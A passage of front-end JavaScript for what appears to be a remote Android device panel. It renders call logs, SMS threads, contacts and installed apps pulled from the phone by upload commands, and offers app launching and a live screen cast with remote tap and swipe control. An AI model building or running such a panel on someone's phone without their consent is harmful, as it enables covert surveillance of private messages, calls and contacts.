                  p.state === 'granted' ? 'bg-emerald-400' : p.state === 'denied' ? 'bg-rose-400' : 'bg-slate-500'
                }"></span>
                ${esc(p.shortLabel)}
              </span>
            `
            )
            .join('')}
        </div>
      </div>

      <div class="grid grid-cols-2 gap-2.5">
        <button
          type="button"
          data-nav="commands"
          class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 text-left hover:border-blue-500/40 transition-colors cursor-pointer"
        >
          <p class="text-[11px] font-medium text-sky-400">Commands</p>
          <p class="text-xs font-semibold text-white truncate mt-1">Command Center</p>
          <p class="text-[11px] text-slate-400 truncate mt-0.5">Sync device lists</p>
        </button>

        <button
          type="button"
          data-nav="apps"
          class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 text-left hover:border-blue-500/40 transition-colors cursor-pointer"
        >
          <p class="text-[11px] font-medium text-sky-400">Applications</p>
          <p class="text-xs font-semibold text-white truncate mt-1">Installed Apps</p>
          <p class="text-[11px] font-mono-tabular text-slate-400 truncate mt-0.5">${enabledApps.length} apps · Launch</p>
        </button>
      </div>

      <div class="grid grid-cols-3 gap-2">
        <button
          type="button"
          data-nav="phone"
          class="p-3 rounded-2xl bg-[#111520] border border-slate-800/80 text-left hover:border-blue-500/40 transition-colors cursor-pointer"
        >
          <p class="text-[11px] font-medium text-slate-400">Calls</p>
          <p class="text-xs font-semibold text-white truncate mt-1">${latestCall ? esc(latestCall.name) : `${state.calllog.length} logs`}</p>
          <p class="text-[10px] font-mono-tabular text-slate-400 truncate mt-0.5">${latestCall ? esc(latestCall.type) : 'Call Log'}</p>
        </button>

        <button
          type="button"
          data-nav="messages"
          class="p-3 rounded-2xl bg-[#111520] border border-slate-800/80 text-left hover:border-blue-500/40 transition-colors cursor-pointer"
        >
          <p class="text-[11px] font-medium text-slate-400">Messages${unreadCount > 0 ? ` (${unreadCount})` : ''}</p>
          <p class="text-xs font-semibold text-white truncate mt-1">${latestMsg ? esc(latestMsg.senderName) : `${state.messages.length} SMS`}</p>
          <p class="text-[10px] text-slate-400 truncate mt-0.5">${latestMsg ? esc(latestMsg.body) : 'Inbox'}</p>
        </button>

        <button
          type="button"
          data-nav="contacts"
          class="p-3 rounded-2xl bg-[#111520] border border-slate-800/80 text-left hover:border-blue-500/40 transition-colors cursor-pointer"
        >
          <p class="text-[11px] font-medium text-slate-400">Contacts</p>
          <p class="text-xs font-semibold text-white truncate mt-1">${state.contacts.length} saved</p>
          <p class="text-[10px] text-slate-400 truncate mt-0.5">Directory</p>
        </button>
      </div>
    </div>
  `;
}

function renderPhoneScreenApp() {
  const tab = state.phoneTab === 'missed' ? 'missed' : 'all';
  const filteredCalls = tab === 'missed'
    ? state.calllog.filter((c) => c.type === 'missed')
    : state.calllog;

  return `
    <div class="min-h-full bg-[#090b10] flex flex-col">
      <div class="sticky top-0 z-10 bg-[#0d111a]/95 backdrop-blur-md px-4 pt-3 pb-2.5 border-b border-slate-800/80">
        <div class="flex items-center justify-between gap-2">
          <div>
            <h2 class="text-sm font-bold text-white">Call Log</h2>
            <p class="text-[11px] font-mono-tabular text-slate-400">${esc(devicePath(state.activeUid, 'calllog'))} · ${state.calllog.length} records</p>
          </div>
          <button
            type="button"
            data-send-upload-cmd="UPLOAD_CALLLOG"
            data-upload-target="calllog"
            class="px-2.5 py-1.5 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
          >
            ↻ Sync
          </button>
        </div>
        <div class="grid grid-cols-2 gap-1 p-1 mt-2.5 bg-[#111520] border border-slate-800 rounded-lg">
          <button type="button" data-phone-tab="all" class="py-1.5 text-xs font-medium rounded-md cursor-pointer ${tab === 'all' ? 'bg-blue-600 text-white' : 'text-slate-400 hover:text-white'}">All</button>
          <button type="button" data-phone-tab="missed" class="py-1.5 text-xs font-medium rounded-md cursor-pointer ${tab === 'missed' ? 'bg-blue-600 text-white' : 'text-slate-400 hover:text-white'}">Missed</button>
        </div>
      </div>

      <div class="divide-y divide-slate-800/80">
        ${filteredCalls.length === 0 ? `
          <div class="p-6 text-center">
            <p class="text-xs text-slate-400">No call records in this view.</p>
          </div>
        ` : filteredCalls
          .map((c) => {
            const typeColor = c.type === 'missed' ? 'text-rose-400' : c.type === 'incoming' ? 'text-emerald-400' : 'text-sky-400';
            const typeLabel = c.type === 'missed' ? 'Missed' : c.type === 'incoming' ? 'Incoming' : 'Outgoing';
            return `
              <div class="px-4 py-3 flex items-center justify-between gap-3 hover:bg-[#111520]">
                <div class="min-w-0">
                  <p class="text-xs font-semibold text-white truncate">${esc(c.name)}</p>
                  <p class="text-[11px] font-mono-tabular text-slate-400 truncate mt-0.5">${esc(c.phoneNumber)}</p>
                </div>
                <div class="text-right shrink-0">
                  <p class="text-[11px] font-semibold ${typeColor}">${esc(typeLabel)}</p>
                  <p class="text-[10px] text-slate-400 font-mono-tabular mt-0.5">${esc(formatDuration(c.durationSec))} · ${esc(c.timestampLabel)}</p>
                </div>
              </div>
            `;
          })
          .join('')}
      </div>
    </div>
  `;
}

function renderMessagesScreen() {
  if (state.activeThreadPhone) {
    const threadMsgs = state.messages
      .filter((m) => m.phoneNumber === state.activeThreadPhone)
      .slice()
      .reverse();
    const title = threadMsgs[0]?.senderName || state.activeThreadPhone;

    return `
      <div class="h-full bg-[#090b10] flex flex-col">
        <div class="sticky top-0 z-10 bg-[#0d111a]/95 px-4 py-3 border-b border-slate-800/80 flex items-center justify-between gap-2 shrink-0">
          <div class="min-w-0">
            <h2 class="text-sm font-bold text-white truncate">${esc(title)}</h2>
            <p class="text-[11px] font-mono-tabular text-slate-400 truncate">${esc(state.activeThreadPhone)}</p>
          </div>
          <button type="button" data-action="close-thread" class="px-2.5 py-1 text-xs bg-[#111520] border border-slate-700 text-slate-200 rounded-lg hover:bg-[#171d2c] cursor-pointer shrink-0">Inbox</button>
        </div>

        <div class="flex-1 overflow-y-auto phone-scroll p-3 space-y-2.5">
          ${threadMsgs
            .map((m) => {
              const outbound = m.direction === 'outbound';
              return `
                <div class="flex flex-col ${outbound ? 'items-end' : 'items-start'}">
                  <div class="max-w-[85%] px-3 py-2 rounded-2xl text-xs leading-relaxed ${outbound ? 'bg-blue-600 text-white' : 'bg-[#111520] border border-slate-800 text-slate-100'}">
                    ${esc(m.body)}
                  </div>
                  <span class="text-[10px] font-mono-tabular text-slate-500 mt-1 px-1">${esc(m.timestampLabel)}</span>
                </div>
              `;
            })
            .join('')}
        </div>
      </div>
    `;
  }

  const threadsMap = new Map();
  for (const m of state.messages) {
    if (!threadsMap.has(m.phoneNumber)) {
      threadsMap.set(m.phoneNumber, {
        phoneNumber: m.phoneNumber,
        senderName: m.senderName,
        lastBody: m.body,
        timestampLabel: m.timestampLabel,
        unreadCount: m.unread ? 1 : 0,
      });
    } else if (m.unread) {
      threadsMap.get(m.phoneNumber).unreadCount += 1;
    }
  }
  const threads = Array.from(threadsMap.values());

  return `
    <div class="min-h-full bg-[#090b10] flex flex-col">
      <div class="sticky top-0 z-10 bg-[#0d111a]/95 backdrop-blur-md px-4 py-3 border-b border-slate-800/80 flex items-center justify-between gap-2">
        <div>
          <h2 class="text-sm font-bold text-white">Messages</h2>
          <p class="text-[11px] font-mono-tabular text-slate-400">${esc(devicePath(state.activeUid, 'messages'))} · ${threads.length} threads</p>
        </div>
        <button
          type="button"
          data-send-upload-cmd="UPLOAD_MESSAGES"
          data-upload-target="messages"
          class="px-2.5 py-1.5 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
        >
          ↻ Sync
        </button>
      </div>

      <div class="divide-y divide-slate-800/80">
        ${threads.length === 0 ? `
          <div class="p-6 text-center">
            <p class="text-xs text-slate-400">No SMS threads yet.</p>
          </div>
        ` : threads
          .map(
            (t) => `
            <button
              type="button"
              data-open-thread="${esc(t.phoneNumber)}"
              class="w-full px-4 py-3 text-left flex items-start justify-between gap-3 hover:bg-[#111520] transition-colors cursor-pointer"
            >
              <div class="min-w-0">
                <p class="text-xs font-semibold text-white truncate">
                  ${esc(t.senderName)}${t.unreadCount > 0 ? ` · <span class="text-sky-400">${t.unreadCount} new</span>` : ''}
                </p>
                <p class="text-[11px] text-slate-400 truncate mt-0.5">${esc(t.lastBody)}</p>
              </div>
              <span class="text-[10px] font-mono-tabular text-slate-500 shrink-0">${esc(t.timestampLabel)}</span>
            </button>
          `
          )
          .join('')}
      </div>
    </div>
  `;
}

function renderContactsScreen() {
  const term = state.contactSearch.toLowerCase();
  const filtered = state.contacts.filter(
    (c) =>
      !term ||
      (c.name || '').toLowerCase().includes(term) ||
      (c.phoneNumber || '').toLowerCase().includes(term)
  );

  return `
    <div class="min-h-full bg-[#090b10] flex flex-col">
      <div class="sticky top-0 z-10 bg-[#0d111a]/95 backdrop-blur-md px-4 pt-3 pb-2.5 border-b border-slate-800/80 space-y-2.5">
        <div class="flex items-center justify-between gap-2">
          <div>
            <h2 class="text-sm font-bold text-white">Contacts</h2>
            <p class="text-[11px] font-mono-tabular text-slate-400">${esc(devicePath(state.activeUid, 'contacts'))} · ${state.contacts.length} saved</p>
          </div>
          <button
            type="button"
            data-send-upload-cmd="UPLOAD_CONTACTS"
            data-upload-target="contacts"
            class="px-2.5 py-1.5 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
          >
            ↻ Sync
          </button>
        </div>
        <input
          id="input-contact-search"
          type="search"
          value="${esc(state.contactSearch)}"
          placeholder="Search name or phone..."
          class="w-full h-9 px-3 text-xs bg-[#111520] border border-slate-800 rounded-lg text-white placeholder:text-slate-500 focus:outline-none focus:border-blue-500"
        />
      </div>

      <div class="divide-y divide-slate-800/80">
        ${filtered.length === 0 ? `
          <div class="p-6 text-center text-xs text-slate-400">No contacts match your search.</div>
        ` : filtered
          .map((c) => {
            const expanded = state.expandedContactId === c.id;
            const initials = (c.name || '?').slice(0, 2).toUpperCase();
            return `
              <div class="px-4 py-3">
                <button
                  type="button"
                  data-toggle-contact="${esc(c.id)}"
                  class="w-full flex items-center justify-between gap-3 text-left cursor-pointer"
                >
                  <div class="flex items-center gap-3 min-w-0">
                    <span class="w-9 h-9 rounded-full bg-blue-600/20 border border-blue-500/35 text-sky-300 text-xs font-bold flex items-center justify-center shrink-0">${esc(initials)}</span>
                    <div class="min-w-0">
                      <p class="text-xs font-semibold text-white truncate">${esc(c.name)}${c.favorite ? ' ★' : ''}</p>
                      <p class="text-[11px] font-mono-tabular text-slate-400 truncate">${esc(c.phoneNumber)}</p>
                    </div>
                  </div>
                  ${c.company || c.email ? `<span class="text-[11px] text-slate-400 shrink-0">${expanded ? 'Hide' : 'Info'}</span>` : ''}
                </button>
                ${expanded && (c.company || c.email) ? `
                  <div class="mt-2.5 pt-2.5 border-t border-slate-800/80 space-y-1 text-[11px] text-slate-300">
                    ${c.company ? `<p>Company: <span class="text-white">${esc(c.company)}</span></p>` : ''}
                    ${c.email ? `<p>Email: <span class="text-white font-mono-tabular">${esc(c.email)}</span></p>` : ''}
                  </div>
                ` : ''}
              </div>
            `;
          })
          .join('')}
      </div>
    </div>
  `;
}

function renderAppsScreen() {
  const term = state.appSearch.toLowerCase();
  const uniqueCats = Array.from(new Set(state.apps.map((a) => a.category).filter(Boolean)));
  const categories = uniqueCats.length > 1 ? ['All', ...uniqueCats] : [];
  if (categories.length === 0 || !categories.includes(state.appCategory)) {
    state.appCategory = 'All';
  }
  const filtered = state.apps.filter((a) => {
    const matchCat = state.appCategory === 'All' || a.category === state.appCategory;
    const matchTerm =
      !term ||
      (a.name || '').toLowerCase().includes(term) ||
      (a.packageName || '').toLowerCase().includes(term);
    return matchCat && matchTerm;
  });

  return `
    <div class="min-h-full bg-[#090b10] flex flex-col">
      <div class="sticky top-0 z-10 bg-[#0d111a]/95 backdrop-blur-md px-4 pt-3 pb-2.5 border-b border-slate-800/80 space-y-2.5">
        <div class="flex items-center justify-between gap-2">
          <div>
            <h2 class="text-sm font-bold text-white">Installed Apps</h2>
            <p class="text-[11px] font-mono-tabular text-slate-400">${esc(devicePath(state.activeUid, 'apps'))} · ${state.apps.length} installed</p>
          </div>
          <button
            type="button"
            data-send-upload-cmd="UPLOAD_APPS"
            data-upload-target="apps"
            class="px-2.5 py-1.5 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
          >
            ↻ Sync
          </button>
        </div>

        <input
          id="input-app-search"
          type="search"
          value="${esc(state.appSearch)}"
          placeholder="Search apps or packages..."
          class="w-full h-9 px-3 text-xs bg-[#111520] border border-slate-800 rounded-lg text-white placeholder:text-slate-500 focus:outline-none focus:border-blue-500"
        />

        <form id="form-launch-app-pkg" class="flex items-center gap-1.5">
          <input
            id="input-launch-pkg"
            name="packageName"
            type="text"
            maxlength="160"
            required
            placeholder="Launch package (e.g. com.whatsapp)"
            class="flex-1 min-w-0 h-8 px-2.5 text-xs font-mono-tabular bg-[#111520] border border-slate-800 focus:border-blue-500 focus:outline-none rounded-lg text-white placeholder:text-slate-500"
          />
          <button
            type="submit"
            class="h-8 px-3 text-xs font-semibold bg-blue-600 hover:bg-blue-500 text-white rounded-lg cursor-pointer shrink-0"
          >
            Launch
          </button>
        </form>

        ${categories.length > 0 ? `
          <div class="flex items-center gap-1 overflow-x-auto pb-0.5">
            ${categories
              .map(
                (cat) => `
                <button
                  type="button"
                  data-app-cat="${esc(cat)}"
                  class="px-2.5 py-1 text-[11px] font-medium rounded-md whitespace-nowrap cursor-pointer ${state.appCategory === cat ? 'bg-blue-600 text-white' : 'bg-[#111520] text-slate-400 hover:text-white'}"
                >
                  ${esc(cat)}
                </button>
              `
              )
              .join('')}
          </div>
        ` : ''}
      </div>

      <div class="divide-y divide-slate-800/80">
        ${filtered.length === 0 ? `
          <div class="p-6 text-center text-xs text-slate-400">No applications found.</div>
        ` : filtered
          .map((a) => {
            const glyph = getAppGlyph(a.name);
            return `
              <div class="px-4 py-3 flex items-center justify-between gap-3 hover:bg-[#111520]/70">
                <div class="flex items-center gap-3 min-w-0 ${a.enabled ? '' : 'opacity-50'}">
                  <span class="w-10 h-10 rounded-xl ${glyph.bg} text-xs font-bold flex items-center justify-center shrink-0">${esc(glyph.label)}</span>
                  <div class="min-w-0">
                    <p class="text-xs font-semibold text-white truncate">${esc(a.name)}</p>
                    <p class="text-[10px] font-mono-tabular text-slate-400 truncate">${esc(a.packageName)}</p>
                  </div>
                </div>

                <button
                  type="button"
                  data-launch-request-id="${esc(a.id)}"
                  class="px-3 py-1.5 text-[11px] font-semibold bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
                  title="Send LAUNCH_APP request to device"
                >
                  Launch ↗
                </button>
              </div>
            `;
          })
          .join('')}
      </div>
    </div>
  `;
}

function clearScreenOverlayNow() {
  if (state.markerClearTimer) {
    clearTimeout(state.markerClearTimer);
    state.markerClearTimer = null;
  }
  state.lastTapMarker = null;
  state.swipeTrail = null;
  const layer = document.getElementById('remote-screen-dot-layer');
  if (layer) layer.innerHTML = '';
}

function scheduleClearScreenOverlay(delayMs = 210) {
  if (state.markerClearTimer) {
    clearTimeout(state.markerClearTimer);
  }
  state.markerClearTimer = setTimeout(() => {
    state.markerClearTimer = null;
    state.lastTapMarker = null;
    state.swipeTrail = null;
    const layer = document.getElementById('remote-screen-dot-layer');
    if (layer) layer.innerHTML = '';
  }, delayMs);
}

function buildTapDotMarkup(marker) {
  if (!marker) return '';
  const left = `${(marker.xPercent * 100).toFixed(2)}%`;
  const top = `${(marker.yPercent * 100).toFixed(2)}%`;
  if (marker.pressed) {
    return `
      <span
        class="tap-dot-core bg-sky-400"
        style="left:${left};top:${top}"
      ></span>
    `;
  }
  return `
    <span
      class="tap-dot-ring border-2 border-sky-400 bg-sky-400/25"
      style="left:${left};top:${top}"
    ></span>
    <span
      class="tap-dot-core tap-dot-fade bg-sky-400"
      style="left:${left};top:${top}"
    ></span>
  `;
}

function buildSwipeTrailMarkup(trail) {
  if (!trail) return '';
  const x1 = (trail.startXPercent * 100).toFixed(2);
  const y1 = (trail.startYPercent * 100).toFixed(2);
  const x2 = (trail.endXPercent * 100).toFixed(2);
  const y2 = (trail.endYPercent * 100).toFixed(2);
  const lineColor = trail.active ? '#38bdf8' : '#3b82f6';
  const dotClass = trail.active ? 'bg-sky-400' : 'bg-blue-400 tap-dot-fade';
  const wrapClass = trail.active ? '' : 'tap-dot-fade';

  return `
    <div class="absolute inset-0 pointer-events-none ${wrapClass}">
      <svg class="absolute inset-0 w-full h-full pointer-events-none" viewBox="0 0 100 100" preserveAspectRatio="none">
        <line
          x1="${x1}"
          y1="${y1}"
          x2="${x2}"
          y2="${y2}"
          stroke="${lineColor}"
          stroke-width="1.3"
          stroke-linecap="round"
          stroke-opacity="0.9"
        />
      </svg>
      <span
        class="absolute w-3 h-3 rounded-full border-2 border-white/80 bg-[#090b10]/80 pointer-events-none"
        style="left:${x1}%;top:${y1}%;transform:translate3d(-50%,-50%,0)"
      ></span>
      ${
        trail.active
          ? ''
          : `<span class="tap-dot-ring border-2 border-sky-400 bg-sky-400/25" style="left:${x2}%;top:${y2}%"></span>`
      }
      <span
        class="tap-dot-core ${dotClass}"
        style="left:${x2}%;top:${y2}%"
      ></span>
    </div>
  `;
}

function renderTapDotLayer(marker) {
  const layer = document.getElementById('remote-screen-dot-layer');
  if (layer) {
    layer.innerHTML = buildTapDotMarkup(marker);
  }
}

function renderSwipeTrailLayer(trail) {
  const layer = document.getElementById('remote-screen-dot-layer');
  if (layer) {
    layer.innerHTML = buildSwipeTrailMarkup(trail);
  }
}

async function smoothSwapRemoteScreenImage(nextSrc) {
  if (!nextSrc || state.lastCommittedFrameSrc === nextSrc || state.latestPendingFrameSrc === nextSrc) return;
  state.latestPendingFrameSrc = nextSrc;
  const token = ++state.frameSwapToken;

  const baseImg = document.getElementById('remote-screen-image');
  const nextImg = document.getElementById('remote-screen-image-next');
  if (!baseImg) return;

  if (!nextImg) {
    try {
      const preloader = new Image();
      preloader.decoding = 'sync';
      preloader.src = nextSrc;
      if (typeof preloader.decode === 'function') await preloader.decode();
    } catch {
      // Fallback
    }
    if (token !== state.frameSwapToken || state.screen !== 'screen') return;
    baseImg.src = nextSrc;
    state.lastCommittedFrameSrc = nextSrc;
    state.latestPendingFrameSrc = '';
    return;
  }

  try {
    nextImg.decoding = 'sync';
    nextImg.src = nextSrc;
    if (typeof nextImg.decode === 'function') {
      await nextImg.decode();
    } else if (!nextImg.complete) {
      await new Promise((resolve) => {
        nextImg.onload = resolve;
        nextImg.onerror = resolve;
      });
    }
  } catch {
    // Fallback to direct swap if decode throws
  }

  if (token !== state.frameSwapToken || state.screen !== 'screen') return;

  // Instant opaque swap (no transparency ghosting/reflection)
  nextImg.style.transition = 'none';
  nextImg.style.visibility = 'visible';
  nextImg.style.opacity = '1';

  try {
    baseImg.decoding = 'sync';
    baseImg.src = nextSrc;
    if (typeof baseImg.decode === 'function') {
      await baseImg.decode();
    }
  } catch {
    // Ignore
  }

  if (token !== state.frameSwapToken || state.screen !== 'screen') return;

  state.lastCommittedFrameSrc = nextSrc;
  state.latestPendingFrameSrc = '';
  nextImg.style.visibility = 'hidden';
  nextImg.style.opacity = '0';
}

let remoteScreenResizeObserver = null;

function syncRemoteScreenAreaBounds() {
  const area = document.getElementById('remote-screen-area');
  if (!area) return;
  const maxW = Math.max(120, Math.floor(area.clientWidth - 16));
  const maxH = Math.max(120, Math.floor(area.clientHeight - 12));
  area.style.setProperty('--stage-max-w', `${maxW}px`);
  area.style.setProperty('--stage-max-h', `${maxH}px`);
}

function attachRemoteScreenAreaObserver() {
  const area = document.getElementById('remote-screen-area');
  if (!area) return;
  syncRemoteScreenAreaBounds();
  if (typeof ResizeObserver === 'function') {
    if (remoteScreenResizeObserver) remoteScreenResizeObserver.disconnect();
    remoteScreenResizeObserver = new ResizeObserver(() => syncRemoteScreenAreaBounds());
    remoteScreenResizeObserver.observe(area);
  }
}

function renderLiveScreenView() {
  const sc = state.screenData;
  const tapMarker = state.lastTapMarker;
  const sizeMode = state.screenSizeMode || 'normal';
  const isMini = sizeMode === 'mini';
  const isMax = sizeMode === 'max';
  const { streaming, allowed, started, stopped, permDenied } = getEffectiveCastState();
  const updatedText = sc?.updatedAt ? new Date(Number(sc.updatedAt)).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' }) : 'Waiting';
  state.lastCommittedFrameSrc = sc?.imageSrc || '';
  state.latestPendingFrameSrc = '';

  const imgStyle = isMini
    ? 'max-width:var(--stage-max-w,calc(100cqw - 16px));max-height:min(210px,var(--stage-max-h,calc(100cqh - 12px)));'
    : 'max-width:var(--stage-max-w,calc(100cqw - 16px));max-height:var(--stage-max-h,calc(100cqh - 12px));';

  const fallbackStyle = isMini
    ? 'height:min(200px,var(--stage-max-h,200px));max-width:var(--stage-max-w,calc(100cqw - 16px));aspect-ratio:9/19;'
    : 'height:var(--stage-max-h,min(420px,calc(100cqh - 12px)));max-width:var(--stage-max-w,calc(100cqw - 16px));aspect-ratio:9/19;';

  return `
    <div class="h-full min-h-0 bg-[#07090e] flex flex-col overflow-hidden">
      <div class="shrink-0 bg-[#0d111a]/95 backdrop-blur-md px-3 sm:px-4 py-1.5 border-b border-slate-800/80 flex items-center justify-between gap-2">
        <div class="min-w-0">
          <h2 class="text-xs sm:text-sm font-bold text-white truncate">Live Screen</h2>
          <p id="remote-screen-subtitle" class="text-[10px] sm:text-[11px] font-mono-tabular text-slate-400 truncate">${esc(devicePath(state.activeUid, 'screen'))} · ${esc(updatedText)}</p>
        </div>
        <div class="flex items-center gap-1.5 shrink-0">
          <span
            id="remote-screen-live-badge"
            class="px-1.5 py-0.5 text-[9px] sm:text-[10px] font-mono-tabular font-semibold rounded-md border ${
              streaming
                ? 'bg-emerald-500/20 border-emerald-400/50 text-emerald-300'
                : permDenied
                  ? 'bg-rose-500/15 border-rose-400/50 text-rose-300'
                  : allowed
                    ? 'bg-blue-600/20 border-blue-400/45 text-sky-300'
                    : 'bg-[#111520] border-slate-700 text-slate-400'
            }"
          >${streaming ? 'LIVE' : permDenied ? 'DENIED' : allowed ? 'ALLOWED' : 'IDLE'}</span>
          <div class="inline-flex items-center p-0.5 rounded-lg bg-[#111520] border border-slate-800 text-[10px] font-mono-tabular">
            <button
              type="button"
              data-screen-size="mini"
              class="px-1.5 py-0.5 rounded cursor-pointer ${isMini ? 'bg-blue-600 text-white' : 'text-slate-400 hover:text-white'}"
              title="Minimize screen preview"
            >
              Mini
            </button>
            <button
              type="button"
              data-screen-size="normal"
              class="px-1.5 py-0.5 rounded cursor-pointer ${sizeMode === 'normal' ? 'bg-blue-600 text-white' : 'text-slate-400 hover:text-white'}"
              title="Fit screen cleanly"
            >
              Fit
            </button>
            <button
              type="button"
              data-screen-size="max"
              class="px-1.5 py-0.5 rounded cursor-pointer ${isMax ? 'bg-blue-600 text-white font-semibold' : 'text-slate-400 hover:text-white'}"
              title="Maximize screen full view"
            >
              Max
            </button>
          </div>
          <button
            type="button"
            id="btn-screen-sound-toggle"
            data-action="toggle-screen-sound"
            class="px-1.5 py-1 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${getSoundToggleVisuals().cls}"
            title="${esc(getSoundToggleVisuals().title)}"
          >
            ${esc(getSoundToggleVisuals().text)}
          </button>
          <button
            type="button"
            data-send-upload-cmd="CAPTURE_SCREEN"
            data-upload-target="screen"
            class="px-2 py-1 text-[10px] sm:text-[11px] font-mono-tabular font-semibold bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer"
            title="Capture screenshot"
          >
            ↻
          </button>
        </div>
      </div>

      <div class="flex-1 min-h-0 overflow-hidden grid ${
        isMax
          ? 'grid-cols-1 grid-rows-[1fr_auto]'
          : 'grid-cols-1 grid-rows-[auto_1fr_auto] md:grid-cols-[minmax(0,1fr)_320px] lg:grid-cols-[minmax(0,1fr)_360px] md:grid-rows-[auto_1fr]'
      }">
        ${isMax ? '' : `
        <div class="row-start-1 md:col-start-2 md:row-start-1 md:border-l md:border-slate-800/80 md:bg-[#0b0e16]/90 px-2.5 sm:px-3 pt-1.5 pb-1 md:p-3 md:pb-2">
          <div class="w-full max-w-lg md:max-w-none mx-auto space-y-1.5 md:space-y-2.5">
            <div class="md:p-2.5 md:rounded-xl md:bg-[#111520] md:border md:border-slate-800/80 space-y-1.5 md:space-y-2">
              <div class="hidden md:flex items-center justify-between text-[10px] font-semibold uppercase tracking-wider text-slate-400">
                <span>Cast Stream</span>
                <span class="font-mono-tabular text-slate-500">1 → 2 → 3</span>
              </div>
              <div class="grid grid-cols-3 gap-1.5">
                <button
                  type="button"
                  id="btn-cast-allow"
                  data-cast-step="allow"
                  class="py-1.5 px-2 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${
                    allowed
                      ? 'bg-blue-600/25 border-blue-400/60 text-sky-200'
                      : permDenied
                        ? 'bg-rose-500/15 border-rose-400/50 text-rose-200 hover:bg-rose-500/25'
                        : 'bg-[#111520] border-blue-500/35 text-sky-300 hover:bg-blue-600/15'
                  }"
                >
                  ${allowed ? '✓ 1. Allow' : permDenied ? '! 1. Allow' : '1. Allow'}
                </button>
                <button
                  type="button"
                  id="btn-cast-start"
                  data-cast-step="start"
                  class="py-1.5 px-2 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${
                    started
                      ? 'bg-emerald-500/25 border-emerald-400/70 text-emerald-200'
                      : 'bg-[#111520] border-emerald-500/35 text-emerald-300 hover:bg-emerald-500/15'
                  }"
                >
                  ${streaming ? '● 2. Live' : started ? '▶ 2. Starting' : '2. Start'}
                </button>
                <button
                  type="button"
                  id="btn-cast-stop"
                  data-cast-step="stop"
                  class="py-1.5 px-2 text-[10px] sm:text-[11px] font-mono-tabular font-semibold border rounded-lg cursor-pointer transition-colors ${
                    stopped
                      ? 'bg-rose-500/25 border-rose-400/70 text-rose-200'
                      : 'bg-[#111520] border-rose-500/35 text-rose-300 hover:bg-rose-500/15'
                  }"
                >
                  ${stopped ? '■ 3. Stopped' : '3. Stop'}
                </button>
              </div>
              <div id="remote-screen-perm-strip" class="flex items-center gap-1 flex-wrap text-[9px] sm:text-[10px] font-mono-tabular">
                ${buildLiveScreenPermStripHtml()}
              </div>
            </div>

            <form
              id="form-screen-frame-config"
              class="px-2 py-1.5 md:p-2.5 rounded-xl bg-[#10141f]/95 md:bg-[#111520] border border-slate-800/80 text-[10px] sm:text-[11px] font-mono-tabular space-y-1.5"
            >
              <div class="hidden md:flex items-center justify-between text-[10px] font-sans font-semibold uppercase tracking-wider text-slate-400">
                <span>Stream Quality</span>
                <span class="font-mono-tabular text-slate-500">50-5000ms · 2-100%</span>
              </div>
              <div class="flex items-center justify-between gap-2 md:grid md:grid-cols-[1fr_1fr_auto] md:items-end md:gap-2">
                <div class="flex items-center gap-1.5 md:block min-w-0">
                  <label for="input-screen-delay-ms" class="text-slate-400 shrink-0 md:block md:text-[10px] md:mb-1">Delay (ms)</label>
                  <input
                    id="input-screen-delay-ms"
                    name="frameDelayMs"
                    type="number"
                    min="50"
                    max="5000"
                    step="50"
                    value="${esc(state.screenFrameDelayMs)}"
                    title="Frame delay in ms (50-5000)"
                    class="w-[54px] md:w-full min-w-0 h-6 md:h-7 px-1.5 md:px-2 text-[10px] sm:text-[11px] bg-[#090b10] border border-slate-700/80 focus:border-blue-500 focus:outline-none rounded-md md:rounded-lg text-white"
                  />
                </div>
                <div class="flex items-center gap-1.5 md:block min-w-0">
                  <label for="input-screen-quality" class="text-slate-400 shrink-0 md:block md:text-[10px] md:mb-1">Qual%</label>
                  <input
                    id="input-screen-quality"
                    name="imageQuality"
                    type="number"
                    min="2"
                    max="100"
                    step="1"
                    value="${esc(state.screenImageQuality)}"
                    title="Image quality 2-100%"
                    class="w-[46px] md:w-full min-w-0 h-6 md:h-7 px-1.5 md:px-2 text-[10px] sm:text-[11px] bg-[#090b10] border border-slate-700/80 focus:border-blue-500 focus:outline-none rounded-md md:rounded-lg text-white"
                  />
                </div>
                <button
                  type="submit"
                  class="h-6 md:h-7 px-2.5 text-[10px] sm:text-[11px] font-semibold bg-blue-600 hover:bg-blue-500 text-white rounded-md md:rounded-lg cursor-pointer shrink-0"
                >
                  Apply
                </button>
              </div>
            </form>
          </div>
        </div>
        `}

        <div
          id="remote-screen-area"
          class="screen-stage-area relative ${
            isMax
              ? 'row-start-1 px-1.5 py-1'
              : 'row-start-2 md:col-start-1 md:row-start-1 md:row-span-2 px-2 py-1 md:p-3'
          } w-full h-full min-w-0 min-h-[160px] flex items-center justify-center overflow-hidden"
        >
          <div
            id="remote-screen-stage"
            class="relative inline-flex items-center justify-center bg-black border border-slate-600/85 ring-1 ring-white/10 rounded-xl overflow-hidden shadow-[0_12px_36px_rgba(0,0,0,0.8)] select-none touch-none cursor-crosshair"
            title="Tap or drag on the screen to control device"
          >
            ${sc?.imageSrc ? `
              <img
                id="remote-screen-image"
                src="${esc(sc.imageSrc)}"
                alt="Live Android Device Screen"
                draggable="false"
                decoding="sync"
                style="${imgStyle}"
                class="block w-auto h-auto object-contain pointer-events-none select-none"
              />
              <img
                id="remote-screen-image-next"
                alt=""
                aria-hidden="true"
                draggable="false"
                decoding="sync"
                style="opacity:0;visibility:hidden"
                class="absolute inset-0 w-full h-full object-contain pointer-events-none select-none"
              />
            ` : `
              <div
                id="remote-screen-fallback"
